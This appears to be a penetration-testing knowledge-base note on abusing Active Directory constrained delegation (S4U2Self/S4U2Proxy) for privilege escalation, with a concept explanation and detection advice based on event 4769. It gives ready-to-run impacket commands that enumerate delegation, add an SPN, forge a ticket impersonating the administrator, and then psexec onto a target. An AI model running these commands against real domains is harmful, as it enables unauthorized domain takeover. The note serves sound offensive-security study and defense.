---
note_id: AD-4B-05
title: "Constrained delegation abuse (S4U2Self/S4U2Proxy)"
type: technique
phase: privesc
mitre: [T1558]
impact_tier: standard
state_modifying: false
tools: [rubeus, impacket]
canvas_node_id: f9bca154d9d9
tags: [active-directory, technique, phase/privesc, mitre/T1558]
aliases: ["Constrained delegation abuse (S4U2Self/S4U2Proxy)"]
---

# Constrained delegation abuse (S4U2Self/S4U2Proxy)

**MITRE:** `T1558`  |  **Phase:** `privesc`  |  **Tools:** `rubeus`, `impacket`
> **Detection:** 4769 showing S4U flags set.

---

### Affected object / attribute
**`msDS-AllowedToDelegateTo`** on a service account, plus **`TRUSTED_TO_AUTH_FOR_DELEGATION`**.

### Concept (deep)
The service is restricted to specific SPNs. With **protocol transition**, the service can obtain a ticket **to itself on behalf of any user** (**S4U2Self**), then **S4U2Proxy** to obtain a ticket to the delegated SPN as that user. Compromising the service account → impersonate DA to the allowed service.

### Attack flow (Mermaid)
```mermaid
sequenceDiagram
    participant A as attacker (svc creds)
    participant KDC
    A->>KDC: S4U2Self (Administrator → self)
    KDC-->>A: Ticket to svc for Admin
    A->>KDC: S4U2Proxy (svc → allowed SPN)
    KDC-->>A: Ticket to target as Admin
    A->>A: psexec / DCSync
```

### Exhaustive commands
```bash
# ── Enumerate delegation ─────────────────────────────────────────────
impacket-findDelegation 'corp.local/kcduser':'Password123!' -dc-ip 10.0.1.200

# ── Add an SPN if the account lacks one ─────────────────────────────
python3 addspn.py -u 'corp.local\kcduser' -p 'Password123!' \
  -s host/KCD.corp.local --target-type samname -t kcduser

# ── S4U2Self + S4U2Proxy ─────────────────────────────────────────────
impacket-getST -spn 'cifs/target.corp.local' -impersonate administrator \
  'corp.local/kcduser:Password123!'

# ── Use the ticket ──────────────────────────────────────────────────
export KRB5CCNAME=administrator@cifs_target.corp.local@CORP.LOCAL.ccache
impacket-psexec -k -no-pass corp.local/administrator@target.corp.local
```

### Detection
**4769 S4U2Proxy** without a matching **4768** for the impersonated user; baseline `TrustedToAuthForDelegation`.

---

## Connections
- **Parent MOC:** [[04b - Delegation, Kerberos & Machine Quota]]
- **Related Concepts:** [[Resource-Based Constrained Delegation (RBCD)]], [[Unconstrained delegation abuse]]
- **Tools Used:** [[Rubeus]], [[impacket]]
- **Visual Map:** [[AD.canvas]]
